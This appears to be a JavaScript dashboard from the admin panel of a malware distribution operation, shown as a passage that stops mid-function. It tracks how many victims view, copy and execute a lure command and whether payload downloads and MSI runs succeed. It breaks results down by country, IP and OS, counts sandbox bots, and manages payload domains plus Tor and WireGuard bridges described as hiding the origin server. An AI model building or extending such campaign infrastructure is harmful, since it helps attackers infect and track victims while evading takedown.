// @ts-nocheck
async function loadData(opts = {}) {
  if (_loadInFlight) return;
  if (typeof dashTabIsWorks === 'function' && dashTabIsWorks('stats')) return;
  if (!opts.force && document.hidden) return;
  if (!opts.force && !document.getElementById('tab-stats')?.classList.contains('active')) return;
  _loadInFlight = true;

  try {
    const extra = opts.fresh ? { fresh: '1' } : {};
    const res  = await fetch(`${STATS_API}?${statsQuery(extra)}`, FETCH_OPTS);
    const data = await res.json();
    if (data.db_error) {
      console.error('stats db_error', data.db_error);
      const errEl = document.getElementById('lastUpd');
      if (errEl) errEl.textContent = 'DB: ' + data.db_error;
    }

    const sig = JSON.stringify({
      t: data.totals,
      u: data.unique_ips,
      f: data.funnel,
      del: data.delivery,
      c: data.chart_data,
      co: data.top_countries,
      d: data.top_domains,
      o: data.top_os,
      i: data.top_ips,
      r: data.recent && data.recent[0] ? (data.recent[0].id || data.recent[0].created_at) : 0,
      rf: [document.getElementById('feedEvent')?.value || '', document.getElementById('feedIp')?.value || '', (data.recent || []).length],
      k: data.tokens_list,
    });
    if (sig !== _lastOverviewSig) {
      _lastOverviewSig = sig;
    renderMetrics(data);
    renderFunnel(data.funnel);
    renderDeliveryRing(data.delivery);
    renderChart(data.chart_data, data.period);
    renderCountries(data.top_countries);
      renderDomains(data.top_domains || []);
      renderOs(data.top_os || []);
    renderIPs(data.top_ips);
    renderTokens(data.tokens_list || []);
    fillTokenFilter(data.tokens_list || []);
    refreshCustomSelect(document.getElementById('tokenFilter'));
    refreshCustomSelect(document.getElementById('periodFilter'));
    refreshCustomSelect(document.getElementById('feedEvent'));
      syncStatsResetTokenBtn();
      _statsPainted = true;
      _metricsAnimated = true;
      document.documentElement.classList.add('is-dash-settled');
    }
    renderFeed(data.recent || []);
    if (data.notify) {
      notifySettings = {
        ...notifySettings,
        ...data.notify,
        notify_fields: { ...defaultNotifyFields(), ...(data.notify.notify_fields || {}) }
      };
    }

    const el = document.getElementById('lastUpd');
    if (el) {
      const d = new Date();
      el.textContent = d.toLocaleTimeString(LANG === 'en' ? 'en-US' : 'ru-RU', { hour: '2-digit', minute: '2-digit' });
    }
  } catch(e) { console.error(e) }

  _loadInFlight = false;
}

function renderFunnel(f) {
  if (!f) return;
  lastFunnelData = { views: f.views || 0, copies: f.copies || 0, executes: f.executes || 0 };
  applyFunnelValues();
  document.getElementById('fCopyPct').textContent = t('funnel_copy_pct', { pct: f.conv_copy });
  document.getElementById('fExecPct').textContent = t('funnel_exec_pct', { exec: f.conv_exec, chain: f.conv_chain });
  const botsEl = document.getElementById('fExecBots');
  const botsN = +f.bots || +f.vms || 0;
  if (botsEl) {
    if (botsN > 0) {
      botsEl.hidden = false;
      botsEl.textContent = t('funnel_bots_note', { n: botsN });
    } else {
      botsEl.hidden = true;
      botsEl.textContent = '';
    }
  }
  const max = Math.max(+f.views, +f.copies, +f.executes, 1);
  const setBar = (id, val) => {
    const el = document.getElementById(id);
    if (el) el.style.width = Math.max(4, Math.round((+val / max) * 100)) + '%';
  };
  setBar('fBarViews', f.views);
  setBar('fBarCopies', f.copies);
  setBar('fBarExec', f.executes);
  const steps = document.querySelectorAll('#funnelBox .funnel-step');
  steps.forEach(s => s.classList.remove('is-active'));
  if (+f.executes > 0) steps[2]?.classList.add('is-active');
  else if (+f.copies > 0) steps[1]?.classList.add('is-active');
  else if (+f.views > 0) steps[0]?.classList.add('is-active');
}

function dt(key, fallback) {
  const s = t(key);
  return (!s || s === key) ? fallback : s;
}

function renderDeliveryRing(d) {
  const box = document.getElementById('deliveryRing');
  const bar = document.getElementById('deliveryBar');
  const legend = document.getElementById('deliveryLegend');
  const pctEl = document.getElementById('deliveryPct');
  const donut = document.getElementById('deliveryDonut');
  if (!box || !legend || !pctEl) return;

  d = d || {};
  const exec = Math.max(0, +d.executes || 0);
  const dl = Math.max(0, +d.downloads || 0);
  const run = Math.max(0, +d.run || 0);
  const fail_dl = Math.max(0, +d.fail_download || 0);
  const fail_run = Math.max(0, +d.fail_run || 0);
  const fail_msi = Math.max(0, +d.fail_msi || 0);
  const fail_other = Math.max(0, +d.fail_other || 0);

  const funnel = [
    { n: exec, color: '#8ab4f8', label: dt('delivery_exec', 'Script') },
    { n: dl, color: '#7dd3a0', label: dt('delivery_file', 'File') },
  ];
  const pie = [
    { n: run, color: '#e4c070', label: dt('delivery_run', 'Start') },
    { n: fail_dl, color: '#e07070', label: dt('delivery_fail_dl', 'Fail: DL') },
    { n: fail_run, color: '#e09a4a', label: dt('delivery_fail_run', 'Fail: Run') },
    { n: fail_msi, color: '#c07ae0', label: dt('delivery_fail_msi', 'Fail: MSI') },
    { n: fail_other, color: '#8a8494', label: dt('delivery_fail_other', 'Fail: Other') },
  ];
  const slices = pie.filter(s => s.n > 0);
  const total = slices.reduce((a, s) => a + s.n, 0);
  const rate = dl > 0 ? Math.min(100, Math.round((run / dl) * 100)) : 0;
  pctEl.textContent = total ? (rate + '%') : '—';

  if (bar) { bar.hidden = true; bar.innerHTML = ''; }

  if (donut) {
    const dpr = window.devicePixelRatio || 1;
    const size = 120;
    donut.width = size * dpr;
    donut.height = size * dpr;
    donut.style.width = size + 'px';
    donut.style.height = size + 'px';
    const ctx = donut.getContext('2d');
    ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
    ctx.clearRect(0, 0, size, size);
    const cx = size / 2, cy = size / 2, rOut = 46, rIn = 30;
    ctx.beginPath();
    ctx.arc(cx, cy, (rOut + rIn) / 2, 0, Math.PI * 2);
    ctx.strokeStyle = 'rgba(240,200,120,.08)';
    ctx.lineWidth = rOut - rIn;
    ctx.stroke();
    if (total) {
      let angle = -Math.PI / 2;
      const gap = slices.length > 1 ? 0.07 : 0;
      for (const s of slices) {
        const sweep = Math.max(0.035, (s.n / total) * Math.PI * 2 - gap);
        const a0 = angle + gap / 2;
        const a1 = a0 + sweep;
        ctx.beginPath();
        ctx.arc(cx, cy, rOut, a0, a1);
        ctx.arc(cx, cy, rIn, a1, a0, true);
        ctx.closePath();
        ctx.fillStyle = s.color;
        ctx.fill();
        angle += (s.n / total) * Math.PI * 2;
      }
    }
  }

  const row = (s, base) => {
    const p = base > 0 ? Math.round((s.n / base) * 100) + '%' : '';
    return `<li class="dr-row" style="--c:${s.color}">
      <i class="dr-dot"></i>
      <span class="dr-lbl">${escHtml(s.label)}</span>
      <b class="dr-n">${s.n}</b>
      <span class="dr-p">${p}</span>
    </li>`;
  };
  legend.innerHTML = funnel.map(s => row(s, 0)).join('')
    + '<li class="dr-sep"></li>'
    + pie.map(s => row(s, total)).join('');
}

function animateValue(el, to, dur = 700, kind = 'metric') {
  if (!el) return;
  const target = parseInt(to, 10) || 0;
  const from = parseInt(el.textContent, 10);
  const start = isNaN(from) ? 0 : from;
  if (start === target) { el.textContent = String(target); return; }
  if (_metricsAnimated || window.matchMedia('(prefers-reduced-motion: reduce)').matches) {
    el.textContent = String(target);
    return;
  }
  if (kind === 'metric') {
    el.classList.remove('metric-pop');
    void el.offsetWidth;
    el.classList.add('metric-pop');
  } else if (kind === 'funnel') {
    el.closest('.funnel-step')?.classList.add('val-pop');
    setTimeout(() => el.closest('.funnel-step')?.classList.remove('val-pop'), 500);
  }
  const t0 = performance.now();
  const step = (now) => {
    const p = Math.min((now - t0) / dur, 1);
    const ease = 1 - Math.pow(1 - p, 3);
    el.textContent = String(Math.round(start + (target - start) * ease));
    if (p < 1) requestAnimationFrame(step);
  };
  requestAnimationFrame(step);
}

function renderMetrics(data) {
  const countries = data.top_countries || [];
  let country = '';
  let countryViews = 0;
  for (const row of countries) {
    const name = String(row.country || '').trim();
    if (!name || /^unknown$/i.test(name) || name === '-' || name === '(direct)') continue;
    country = name;
    countryViews = +(row.views || 0);
    break;
  }
  const tokens = data.tokens_list || [];
  const live = tokens.filter(row => (+row.views || 0) > 0).length;
  lastMetricsData = {
    ips: data.unique_ips ?? 0,
    conv: data.funnel?.conv_chain ?? 0,
    country,
    countryViews,
    streams: live,
    streamsTotal: tokens.length
  };
  applyMetricValues();
}

let chartBuildRaf = null;

function easeOutSine(t) {
  return Math.sin((t * Math.PI) / 2);
}

function applyFullChartData(chart) {
  if (!chart?.$fullData) return;
  const f = chart.$fullData;
  chart.data.datasets[0].data = f.views.slice();
  chart.data.datasets[1].data = f.copies.slice();
  chart.data.datasets[2].data = f.executes.slice();
  chart.data.datasets.forEach(ds => {
    ds.pointRadius = 3;
    ds.tension = 0.42;
    ds.fill = true;
  });
}

function runChartLineBuild(chart) {
  if (!chart?.$fullData) return;
  const wrap = document.querySelector('.chart-wrap');
  if (chartBuildRaf) {
    cancelAnimationFrame(chartBuildRaf);
    chartBuildRaf = null;
  }
  applyFullChartData(chart);
    chart.$flowProgress = 1;
    chart.update('none');
    wrap?.classList.remove('flowing');
    wrap?.classList.add('chart-ready');
}

function shouldRunChartFlowNow() {
  const chapter = document.getElementById('chart')?.closest('.story-chapter');
  if (!chapter) return true;
  return chapter.classList.contains('is-revealed') && isChapterVisible(chapter);
}

function buildChartInstance(labels, views, copies, executes) {
  const canvas = document.getElementById('chart');
  if (!canvas) return;
  const key = JSON.stringify({ labels, views, copies, executes });
  if (key === lastChartKey && chartInst && !chartInst.$replayFlow) {
    return;
  }
  if (chartInst) chartInst.$replayFlow = false;
  lastChartKey = key;

  const ctx = canvas.getContext('2d');
  const datasets = [
    { label:'Views',    data:views.slice(), borderColor:'#f0c878', backgroundColor:'rgba(240,200,120,.10)', tension:.35, fill:true, pointRadius:2.5, pointHoverRadius:5, pointBackgroundColor:'#f0c878', pointBorderColor:'#0a0a0a', pointBorderWidth:1.5, borderWidth:2, spanGaps:false },
    { label:'Copies',   data:copies.slice(), borderColor:'#c9a04a', backgroundColor:'rgba(201,160,74,.08)', tension:.35, fill:true, pointRadius:2.5, pointHoverRadius:5, pointBackgroundColor:'#c9a04a', pointBorderColor:'#0a0a0a', pointBorderWidth:1.5, borderWidth:2, spanGaps:false },
    { label:'Executes', data:executes.slice(), borderColor:'#e8d5a3', backgroundColor:'rgba(232,213,163,.06)', tension:.35, fill:true, pointRadius:2.5, pointHoverRadius:5, pointBackgroundColor:'#e8d5a3', pointBorderColor:'#0a0a0a', pointBorderWidth:1.5, borderWidth:2, spanGaps:false },
  ];
  const opts = {
    responsive:true, maintainAspectRatio:false,
    animation:{ duration:400, easing:'easeOutQuart' },
    interaction:{ mode:'index', intersect:false },
    plugins:{
      legend:{ labels:{ color:'#c9a04a', font:{size:10,family:'JetBrains Mono',weight:'500'}, boxWidth:8, boxHeight:8, padding:16, usePointStyle:true, pointStyle:'circle' } },
      tooltip:{ backgroundColor:'rgba(12,12,12,.92)', borderColor:'rgba(240,200,120,.2)', borderWidth:1, titleColor:'#f0c878', bodyColor:'#e8e4d8', titleFont:{size:11,family:'JetBrains Mono',weight:'600'}, bodyFont:{size:11,family:'JetBrains Mono'}, padding:10, cornerRadius:8, boxPadding:4 }
    },
    scales:{
      x:{
        ticks:{ color:'#5a564e', font:{size:10,family:'JetBrains Mono'}, maxRotation:0, autoSkip:true, maxTicksLimit:14 },
        grid:{ color:'rgba(240,200,120,.04)', drawTicks:false }, border:{color:'rgba(240,200,120,.12)'}
      },
      y:{
        ticks:{ color:'#5a564e', font:{size:10,family:'JetBrains Mono'}, padding:8 },
        grid:{ color:'rgba(240,200,120,.04)', drawTicks:false }, border:{color:'rgba(240,200,120,.12)'}, beginAtZero:true
      }
    }
  };

  if (chartInst) {
    chartInst.destroy();
    chartInst = null;
  }

  chartInst = new Chart(ctx, {
    type:'line',
    data:{ labels, datasets },
    options: opts
  });
  chartInst.$fullData = { views, copies, executes };
  chartInst.$flowProgress = 1;
  chartInst.$replayFlow = false;
  applyFullChartData(chartInst);
  chartInst.update('none');

  requestAnimationFrame(() => {
    if (!chartInst) return;
    chartInst.resize();
    runChartLineBuild(chartInst);
  });
}

function renderChart(raw, periodLabel) {
  if (periodLabel) document.getElementById('chartPeriodLbl').textContent = periodLabel;
  lastChartRaw = raw || [];
  chartDays = getChartDaysFromPeriod();

  const days = {};
  const n = Math.min(chartDays, 90);
  for (let i = n - 1; i >= 0; i--) {
    const d = new Date();
    d.setHours(12, 0, 0, 0);
    d.setDate(d.getDate() - i);
    days[d.toISOString().slice(0,10)] = { views:0, copies:0, executes:0 };
  }
  (raw||[]).forEach(r => {
    const key = String(r.day || '').slice(0, 10);
    if (days[key]) days[key] = { views:+r.views||0, copies:+r.copies||0, executes:+r.executes||0 };
  });

  const labels   = Object.keys(days).map(d => d.slice(5));
  const views    = Object.values(days).map(x => x.views);
  const copies   = Object.values(days).map(x => x.copies);
  const executes = Object.values(days).map(x => x.executes);

  buildChartInstance(labels, views, copies, executes);
}

function renderCountries(list) {
  document.getElementById('cntCountries').textContent = t('countries_n', { n: list.length });
  const max = list.length ? Math.max(...list.map(x => +x.views||0), 1) : 1;
  const card = document.getElementById('countriesList')?.closest('.card');
  pulsePanel(card);
  document.getElementById('countriesList').innerHTML = list.length
    ? list.map((c,i) => {
        const pct = Math.round((+c.views||0)/max*100);
        return `
        <div class="country-row live-in" style="--i:${i};animation-delay:${Math.min(i * 0.07, 0.55)}s">
          <div class="country-meta">
            <div class="country-name">
              <span class="country-rank">${i+1}</span>
              ${flagImg(c.country_code)}
              <span>${c.country || 'Unknown'}</span>
            </div>
            <div class="country-stats">
              <span class="country-stat"><span>${c.views||0}</span> ${escHtml(t('stat_views'))}</span>
              <span class="country-stat"><span>${c.copies||0}</span> ${escHtml(t('stat_copies'))}</span>
              <span class="country-stat"><span>${c.executes||0}</span> ${escHtml(t('stat_exec'))}</span>
            </div>
          </div>
          <div class="bar"><div class="bar-inner bar-grow" style="--target:${pct}%;--i:${i}"></div></div>
        </div>`;
      }).join('')
    : '<span class="dash-muted">' + escHtml(t('no_data')) + '</span>';
}

function renderDomains(list) {
  list = (list || []).filter(d => {
    const n = String(d.domain || '').trim().toLowerCase();
    return n && n !== '(direct)' && n !== 'direct' && n !== 'localhost';
  });
  const cnt = document.getElementById('cntDomains');
  if (cnt) cnt.textContent = t('domains_n', { n: list.length });
  const el = document.getElementById('domainsList');
  if (!el) return;
  const max = list.length ? Math.max(...list.map(x => +x.views||0), 1) : 1;
  const totalViews = list.reduce((s, x) => s + (+x.views || 0), 0) || 1;
  pulsePanel(el.closest('.card'));
  el.innerHTML = list.length
    ? list.map((d, i) => {
        const views = +d.views || 0;
        const pct = Math.round(views / max * 100);
        const share = Math.round(views / totalViews * 1000) / 10;
        const name = d.domain;
        return `
        <div class="country-row live-in" style="--i:${i};animation-delay:${Math.min(i * 0.07, 0.55)}s">
          <div class="country-meta">
            <div class="country-name">
              <span class="country-rank">${i+1}</span>
              <span class="domain-host">${escHtml(name)}</span>
              <button type="button" class="domain-reset-btn" data-domain="${escAttr(name)}" title="${escAttr(t('stats_reset_domain'))}">${escHtml(t('stats_reset_domain_short'))}</button>
            </div>
            <div class="country-stats">
              <span class="country-stat"><span>${views}</span> ${escHtml(t('stat_views'))}</span>
              <span class="country-stat"><span>${d.copies||0}</span> ${escHtml(t('stat_copies'))}</span>
              <span class="country-stat"><span>${d.executes||0}</span> ${escHtml(t('stat_exec'))}</span>
              <span class="country-stat" title="unique streams on this domain"><span>${d.stream_count||0}</span> streams</span>
              <span class="country-stat"><span>${share}%</span></span>
            </div>
          </div>
          <div class="bar"><div class="bar-inner bar-grow" style="--target:${pct}%;--i:${i}"></div></div>
        </div>`;
      }).join('')
    : '<span class="dash-muted">' + escHtml(t('no_data')) + '</span>';

  el.querySelectorAll('[data-domain]').forEach(btn => {
    btn.addEventListener('click', () => resetStatsScope('domain', btn.getAttribute('data-domain')));
  });
}

let _panelDomains = [];
let _payloadHost = '';
let _embedHost = '';

function embedPanelDomains() {
  return _panelDomains.filter(d => {
    const k = String(d.kind || 'embed');
    return k !== 'payload' && k !== 'admin' && k !== 'bridge';
  });
}

const PANEL_DOMAIN_KINDS = ['embed', 'payload', 'admin', 'bridge'];

function panelDomainKindLabel(kind) {
  const k = String(kind || 'embed');
  if (k === 'payload') return t('domain_kind_payload');
  if (k === 'admin') return t('domain_kind_admin');
  if (k === 'bridge') return t('domain_kind_bridge');
  return t('domain_kind_embed');
}

function panelDomainKindClass(kind) {
  const k = String(kind || 'embed');
  if (k === 'payload') return ' is-payload';
  if (k === 'admin') return ' is-admin';
  if (k === 'bridge') return ' is-bridge';
  return '';
}

function cyclePanelDomainKind(kind) {
  const k = String(kind || 'embed');
  const i = PANEL_DOMAIN_KINDS.indexOf(k);
  return PANEL_DOMAIN_KINDS[(i + 1) % PANEL_DOMAIN_KINDS.length];
}

async function loadPanelDomains() {
  const fd = new FormData();
  fd.append('action', 'domain_list');
  const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  const data = await res.json();
  _panelDomains = data.domains || [];
  _payloadHost = String(data.payload_host || '').trim();
  _embedHost = String(data.embed_host || '').trim();
  const pb = data.panel_bridge || null;
  _panelDomainInstall = (pb && pb.install_curl) ? String(pb.install_curl) : '';
  const cmdEl = document.getElementById('pdomainInstallCmd');
  if (cmdEl) cmdEl.textContent = _panelDomainInstall || '—';
  renderPanelBridgeIpCards((pb && pb.ips) || []);
  renderHopBridgeConfig(pb);
  renderOnionBridgeConfig(pb);
  renderPanelDomainSettings();
  renderNewStreamDomainPicker();
  return _panelDomains;
}

// ─── Fast hop (WG, no Tor) ───────────────────────────────────────────────────
let _hopBridgeData = null;

function renderHopBridgeConfig(pb) {
  const wrap = document.getElementById('hopBridgeSection');
  if (!wrap) return;
  const hop = (pb && pb.hop) || null;
  _hopBridgeData = hop;
  const endEl = document.getElementById('hopBridgeEnd');
  const pubEl = document.getElementById('hopBridgePub');
  const cmdEl = document.getElementById('hopBridgeCmd');
  const statusEl = document.getElementById('hopBridgeStatus');
  if (endEl && hop) endEl.value = hop.endpoint || '';
  if (pubEl && hop) pubEl.value = hop.middle_pub || '';
  if (cmdEl) {
    cmdEl.textContent = (hop && hop.install_cmd) || t('hop_bridge_not_configured');
  }
  if (statusEl) {
    if (hop && hop.configured) {
      statusEl.textContent = '✓ ' + t('hop_bridge_ready');
      statusEl.style.color = '#6dbf7e';
    } else {
      statusEl.textContent = t('hop_bridge_not_set');
      statusEl.style.color = '#e0a050';
    }
  }
}

async function saveHopBridge() {
  const endpoint = (document.getElementById('hopBridgeEnd')?.value || '').trim();
  const middlePub = (document.getElementById('hopBridgePub')?.value || '').trim();
  const msg = document.getElementById('hopBridgeMsg');
  const fd = new FormData();
  fd.append('action', 'hop_bridge_save');
  fd.append('endpoint', endpoint);
  fd.append('middle_pub', middlePub);
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok) {
      if (msg) { msg.textContent = t('saved') || 'OK'; msg.style.color = '#6dbf7e'; }
      await loadPanelDomains();
    } else {
      if (msg) { msg.textContent = data.error || t('error'); msg.style.color = '#e07070'; }
    }
  } catch (e) {
    if (msg) { msg.textContent = t('error'); msg.style.color = '#e07070'; }
  }
  setTimeout(() => { if (msg) msg.textContent = ''; }, 3000);
}

async function copyHopBridgeCmd(btn) {
  const cmd = _hopBridgeData?.install_cmd || '';
  if (!cmd) return;
  try {
    await navigator.clipboard.writeText(cmd);
    if (btn) {
      const prev = btn.textContent;
      btn.textContent = t('copied') || 'OK';
      setTimeout(() => { btn.textContent = prev; }, 1200);
    }
  } catch (e) {}
}

// ─── Onion Bridge (hidden origin) ────────────────────────────────────────────
let _onionBridgeData = null;

function renderOnionBridgeConfig(pb) {
  const wrap = document.getElementById('onionBridgeSection');
  if (!wrap) return;
  const onion = (pb && pb.onion) || null;
  _onionBridgeData = onion;
  const configured = onion && onion.configured;

  const onionAEl = document.getElementById('onionBridgeA');
  const onionBEl = document.getElementById('onionBridgeB');
  const cmdEl = document.getElementById('onionBridgeCmd');
  const statusEl = document.getElementById('onionBridgeStatus');

  if (onionAEl && onion) onionAEl.value = onion.onion_a || '';
  if (onionBEl && onion) onionBEl.value = onion.onion_b || '';
  if (cmdEl) {
    cmdEl.textContent = (onion && (onion.install_curl || onion.install_cmd))
      || t('onion_bridge_not_configured');
  }
  if (statusEl) {
    if (configured) {
      statusEl.textContent = '✓ ' + t('onion_bridge_ready');
      statusEl.style.color = '#6dbf7e';
    } else {
      statusEl.textContent = t('onion_bridge_not_set');
      statusEl.style.color = '#e0a050';
    }
  }
}

async function saveOnionBridge() {
  const onionA = (document.getElementById('onionBridgeA')?.value || '').trim();
  const onionB = (document.getElementById('onionBridgeB')?.value || '').trim();
  const msg = document.getElementById('onionBridgeMsg');
  const fd = new FormData();
  fd.append('action', 'onion_bridge_save');
  fd.append('onion_a', onionA);
  fd.append('onion_b', onionB);
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok) {
      if (msg) { msg.textContent = t('saved') || 'Сохранено'; msg.style.color = '#6dbf7e'; }
      await loadPanelDomains();
    } else {
      if (msg) { msg.textContent = data.error || t('error'); msg.style.color = '#e07070'; }
    }
  } catch (e) {
    if (msg) { msg.textContent = t('error'); msg.style.color = '#e07070'; }
  }
  setTimeout(() => { if (msg) msg.textContent = ''; }, 3000);
}

async function copyOnionBridgeCmd(btn) {
  const cmd = _onionBridgeData?.install_curl || _onionBridgeData?.install_cmd || '';
  if (!cmd) return;
  try {
    await navigator.clipboard.writeText(cmd);
    if (btn) {
      const prev = btn.textContent;
      btn.textContent = t('copied') || 'OK';
      setTimeout(() => { btn.textContent = prev; }, 1200);
    }
  } catch (e) {}
}

function renderPanelDomainSettings() {
  const el = document.getElementById('pdomainList');
  if (!el) return;
  if (!_panelDomains.length) {
    el.innerHTML = '<span class="pdomain-empty">' + escHtml(t('pdomain_empty')) + '</span>';
    return;
  }
  el.innerHTML = _panelDomains.map(d => {
    const kind = String(d.kind || 'embed');
    const next = cyclePanelDomainKind(kind);
    return `
    <div class="pdomain-row">
      <span class="pdomain-name" title="${escAttr(d.domain)}">${escHtml(d.domain)}</span>
      <button type="button" class="pdomain-kind${panelDomainKindClass(kind)}" onclick="setPanelDomainKind(${d.id}, '${escAttr(next)}')">${escHtml(panelDomainKindLabel(kind))}</button>
      <span class="pdomain-cnt">${escHtml(t('pdomain_streams', { n: d.stream_count }))}</span>
      <button class="pdomain-del" onclick="deletePanelDomain(${d.id})" title="${escAttr(t('delete'))}">✕</button>
    </div>`;
  }).join('');
}

async function addPanelDomain() {
  const inp = document.getElementById('pdomainInput');
  const msg = document.getElementById('pdomainMsg');
  const domain = (inp?.value || '').trim();
  if (!domain) return;
  const fd = new FormData();
  fd.append('action', 'domain_add');
  fd.append('domain', domain);
  fd.append('kind', document.getElementById('pdomainKindPayload')?.checked ? 'payload' : 'embed');
  const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  const data = await res.json();
  if (data.ok) {
    inp.value = '';
    if (msg) { msg.textContent = t('pdomain_added', { domain: data.domain }); msg.style.color = '#6dbf7e'; }
    const kindCb = document.getElementById('pdomainKindPayload');
    if (kindCb) kindCb.checked = false;
    await loadPanelDomains();
  } else {
    if (msg) { msg.textContent = data.error === 'exists' ? t('pdomain_exists') : (data.error || t('error')); msg.style.color = '#e07070'; }
  }
  setTimeout(() => { if (msg) msg.textContent = ''; }, 3000);
}

async function deletePanelDomain(id) {
  const fd = new FormData();
  fd.append('action', 'domain_delete');
  fd.append('id', id);
  await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  await loadPanelDomains();
}

async function setPanelDomainKind(id, kind) {
  const fd = new FormData();
  fd.append('action', 'domain_set_kind');
  fd.append('id', String(id));
  fd.append('kind', kind);
  await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  await loadPanelDomains();
}

let _panelDomainInstall = '';

function renderPanelBridgeIpCards(ips) {
  const el = document.getElementById('pdomainBridgeIpList');
  if (!el) return;
  if (!ips.length) {
    el.innerHTML = '<div class="bridge-ip-empty">' + escHtml(t('user_bridge_ips_empty')) + '</div>';
    return;
  }
  el.innerHTML = ips.map(ip =>
    '<div class="bridge-ip-card" data-ip="' + escAttr(ip) + '">'
    + '<span class="bridge-ip-dot is-checking" data-pdot="' + escAttr(ip) + '"></span>'
    + '<span class="bridge-ip-addr">' + escHtml(ip) + '</span>'
    + '<span class="bridge-ip-meta" data-pmeta="' + escAttr(ip) + '">' + escHtml(t('checking') || '...') + '</span>'
    + '<button class="bridge-ip-del" onclick="deletePanelBridgeIp(\'' + escAttr(ip) + '\')" title="' + escAttr(t('delete')) + '">✕</button>'
    + '</div>'
  ).join('');
  ips.forEach(ip => checkPanelBridgeHealth(ip));
}

async function checkPanelBridgeHealth(ip) {
  const dot = document.querySelector('[data-pdot="' + CSS.escape(ip) + '"]');
  const meta = document.querySelector('[data-pmeta="' + CSS.escape(ip) + '"]');
  if (!dot) return;
  try {
    const fd = new FormData();
    fd.append('action', 'user_bridge_health');
    fd.append('ip', ip);
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    dot.classList.remove('is-checking');
    if (data.online) {
      dot.classList.add('is-online');
      if (meta) meta.textContent = data.ms + 'ms';
    } else {
      dot.classList.add('is-offline');
      if (meta) meta.textContent = t('offline') || 'offline';
    }
  } catch (e) {
    dot.classList.remove('is-checking');
    dot.classList.add('is-offline');
  }
}

async function deletePanelBridgeIp(ip) {
  const fd = new FormData();
  fd.append('action', 'panel_bridge_ip_del');
  fd.append('ip', ip);
  await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  await loadPanelDomains();
}

async function copyPanelDomainInstall(btn) {
  const cmd = _panelDomainInstall || '';
  if (!cmd) return;
  try {
    await navigator.clipboard.writeText(cmd);
    if (btn) {
      const prev = btn.textContent;
      btn.textContent = t('copied') || 'OK';
      setTimeout(() => { btn.textContent = prev; }, 1200);
    }
  } catch (e) {}
}

let _userDomains = [];
let _userDomainInstall = '';

async function loadUserDomains() {
  const el = document.getElementById('udomainList');
  if (!el) return;
  try {
    const fd = new FormData();
    fd.append('action', 'user_domain_list');
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    _userDomains = data.domains || [];
    const ips = data.bridge_ips || [];
    renderBridgeIpCards(ips);
    const inst = data.install || {};
    const cmd = inst.hop_configured
      ? (inst.install_curl || inst.install_local || '')
      : (inst.onion_configured
        ? (inst.install_curl || inst.onion_install_cmd || inst.install_local || '')
        : (inst.install_curl || inst.install_local || ''));
    _userDomainInstall = cmd;
    const cmdEl = document.getElementById('udomainInstallCmd');
    if (cmdEl) cmdEl.textContent = cmd || '—';
    if (data.payload_host) _payloadHost = String(data.payload_host).trim();
    else if (data.panel_payload_host) _payloadHost = String(data.panel_payload_host).trim();
    renderUserDomainSettings();
  } catch (e) {
    el.innerHTML = '<span class="pdomain-empty">' + escHtml(t('error')) + '</span>';
  }
}

function renderUserDomainSettings() {
  const el = document.getElementById('udomainList');
  if (!el) return;
  if (!_userDomains.length) {
    el.innerHTML = '<span class="pdomain-empty">' + escHtml(t('pdomain_empty')) + '</span>';
    return;
  }
  el.innerHTML = _userDomains.map(d => {
    const kind = String(d.kind || 'embed');
    const next = kind === 'payload' ? 'embed' : 'payload';
    return `
    <div class="pdomain-row">
      <span class="pdomain-name" title="${escAttr(d.domain)}">${escHtml(d.domain)}</span>
      <button type="button" class="pdomain-kind${panelDomainKindClass(kind)}" onclick="setUserDomainKind(${d.id}, '${escAttr(next)}')">${escHtml(panelDomainKindLabel(kind))}</button>
      <button class="pdomain-del" onclick="deleteUserDomain(${d.id})" title="${escAttr(t('delete'))}">✕</button>
    </div>`;
  }).join('');
}

async function addUserDomain() {
  const inp = document.getElementById('udomainInput');
  const msg = document.getElementById('udomainMsg');
  const domain = (inp?.value || '').trim();
  if (!domain) return;
  const fd = new FormData();
  fd.append('action', 'user_domain_add');
  fd.append('domain', domain);
  fd.append('kind', document.getElementById('udomainKindPayload')?.checked ? 'payload' : 'embed');
  const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  const data = await res.json();
  if (data.ok) {
    inp.value = '';
    if (msg) { msg.textContent = t('pdomain_added', { domain: data.domain }); msg.style.color = '#6dbf7e'; }
    const kindCb = document.getElementById('udomainKindPayload');
    if (kindCb) kindCb.checked = false;
    await loadUserDomains();
  } else {
    if (msg) { msg.textContent = data.error === 'exists' ? t('pdomain_exists') : (data.error || t('error')); msg.style.color = '#e07070'; }
  }
  setTimeout(() => { if (msg) msg.textContent = ''; }, 3000);
}

async function deleteUserDomain(id) {
  const fd = new FormData();
  fd.append('action', 'user_domain_delete');
  fd.append('id', id);
  await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  await loadUserDomains();
}

async function setUserDomainKind(id, kind) {
  const fd = new FormData();
  fd.append('action', 'user_domain_set_kind');
  fd.append('id', id);
  fd.append('kind', kind);
  await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  await loadUserDomains();
}

function renderBridgeIpCards(ips) {
  const el = document.getElementById('udomainBridgeIpList');
  if (!el) return;
  if (!ips.length) {
    el.innerHTML = '<div class="bridge-ip-empty">' + escHtml(t('user_bridge_ips_empty')) + '</div>';
    return;
  }
  el.innerHTML = ips.map(ip =>
    '<div class="bridge-ip-card" data-ip="' + escAttr(ip) + '">'
    + '<span class="bridge-ip-dot is-checking" data-dot="' + escAttr(ip) + '"></span>'
    + '<span class="bridge-ip-addr">' + escHtml(ip) + '</span>'
    + '<span class="bridge-ip-meta" data-meta="' + escAttr(ip) + '">' + escHtml(t('checking') || '...') + '</span>'
